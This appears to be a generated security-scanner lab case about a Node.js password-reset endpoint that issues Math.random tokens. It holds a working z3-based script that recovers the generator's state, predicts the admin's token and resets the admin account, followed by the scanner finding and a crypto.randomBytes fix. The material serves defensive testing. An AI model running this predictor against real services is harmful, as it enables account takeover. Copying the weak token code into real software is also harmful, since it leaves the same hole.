# JavaScript makes a password or token with Math.random

Tested on 2026-12-30 with Node.js 26.15.1, npm 11.21.3, express 5.3.0, react 19.3.1, react-dom 19.3.1, @electric-sql/pglite 0.6.4, webpack 5.114.5, z3-solver 5.5.0, typescript 7.1.2.
Written by `labs/run.sh`. Don't edit this file, change the case instead.

## 1. The unsafe code
````sh
write server.js <<'E'
import crypto from 'node:crypto';
import express from 'express';

const app = express();
const tokens = new Map();
app.get('/forgot-password', (req, res) => {
  const resetToken = Math.random();
  tokens.set(String(resetToken), req.query.user);
  // The token goes to the user by email. An attacker only sees their own.
  res.send(req.query.user === 'eve' ? String(resetToken) : 'We sent you an email');
});
app.get('/reset', (req, res) => res.send(`New password for: ${tokens.get(req.query.token)}`));
app.listen(process.env.PORT);
E
# Calculates the next number of Math.random from the last ones. The solver z3 finds the
# state of Math.random that fits them.
write attack.js <<'E'
import { init } from 'z3-solver';

const M = (1n << 64n) - 1n;
const site = `http://127.0.0.1:${process.env.PORT}`;
const page = async (path) => (await fetch(site + path)).text();

// Math.random of Node.js uses the algorithm xorshift128+, and gives out each group of 64
// numbers backwards. Its versions turn the state into a number in different ways.
const ways = [
  { bits: 52, sum: false }, // Node.js 22 and older
  { bits: 53, sum: false }, // Node.js 24
  { bits: 53, sum: true }, // Node.js 26 and newer
];
const next = ([s0, s1]) => {
  let x = s0;
  x ^= (x << 23n) & M; x ^= x >> 17n; x ^= s1; x ^= s1 >> 26n;
  return [s1, x];
};
const number = (way, [s0, s1]) => {
  const value = (way.sum ? s0 + s1 : s0) & M;
  return Number(value >> BigInt(64 - way.bits)) / 2 ** way.bits;
};

// solve finds the state before these numbers, or nothing if they don't fit. The solver z3
// tries out the 128 bits of the state.
const { Context } = await init();
const z = Context('main');
async function solve(way, numbers) {
  const start = [z.BitVec.const('s0', 64), z.BitVec.const('s1', 64)];
  const solver = new z.Solver();
  let [s0, s1] = start;
  for (const seen of numbers) {
    let x = s0;
    x = x.xor(x.shl(23)); x = x.xor(x.lshr(17)); x = x.xor(s1); x = x.xor(s1.lshr(26));
    [s0, s1] = [s1, x];
    const value = way.sum ? s0.add(s1) : s0;
    const bits = z.BitVec.val(BigInt(seen * 2 ** way.bits), way.bits);
    solver.add(value.extract(63, 64 - way.bits).eq(bits));
  }
  if ((await solver.check()) !== 'sat') return;
  const model = solver.model();
  return start.map((bits) => model.eval(bits).value());
}

const mine = [];
for (let i = 0; i < 100; i++) mine.push(await page('/forgot-password?user=eve'));
await page('/forgot-password?user=admin');

// Six of our numbers from the same group are enough to calculate all that come later.
const numbers = mine.map(Number);
if (numbers.some(Number.isNaN)) throw new Error('These tokens do not come from Math.random');
let way, state;
const fits = (w) => numbers.every((n) => Number.isInteger(n * 2 ** w.bits));
for (way of ways.filter(fits)) {
  for (let i = 0; !state && i + 6 <= numbers.length; i += 6) {
    state = await solve(way, numbers.slice(i, i + 6).reverse());
  }
  if (state) break;
}
if (!state) throw new Error('Node.js calculates its random numbers in another way now');
for (let n = 0; n < 300; n++) {
  state = next(state);
  const guess = number(way, state);
  if (numbers.includes(guess)) continue;
  const answer = await page(`/reset?token=${guess}`);
  if (answer.includes('admin')) {
    console.log(`Calculated: ${guess}\n${answer}`);
    break;
  }
}
process.exit(0);
E
````

## 2. Attack it
````sh
serve node server.js
node attack.js | shows 'New password for: admin'
````

The attack works:
````text
Calculated: 0.7719086626937139
New password for: admin
````

## 3. What Oopsdex finds
````text
server.js:7
  const resetToken = Math.random();
````

## 4. Step 1 of the fix

> 1. In Node.js: `crypto.randomBytes(32).toString("hex")`

````sh
sed -i "s/Math.random()/crypto.randomBytes(32).toString('hex')/" server.js
````

Ran with Node.js 26.15.1, express 5.3.0, z3-solver 5.5.0.
The attack fails, the app still works, and Oopsdex no longer reports the code:
````text
file:///app/attack.js:51
if (numbers.some(Number.isNaN)) throw new Error('These tokens do not come from Math.random');
                                      ^
Error: These tokens do not come from Math.random
    at file:///app/attack.js:51:39
    at process.processTicksAndRejections (node:internal/process/task_queues:104:5)
Node.js v26.15.1
````
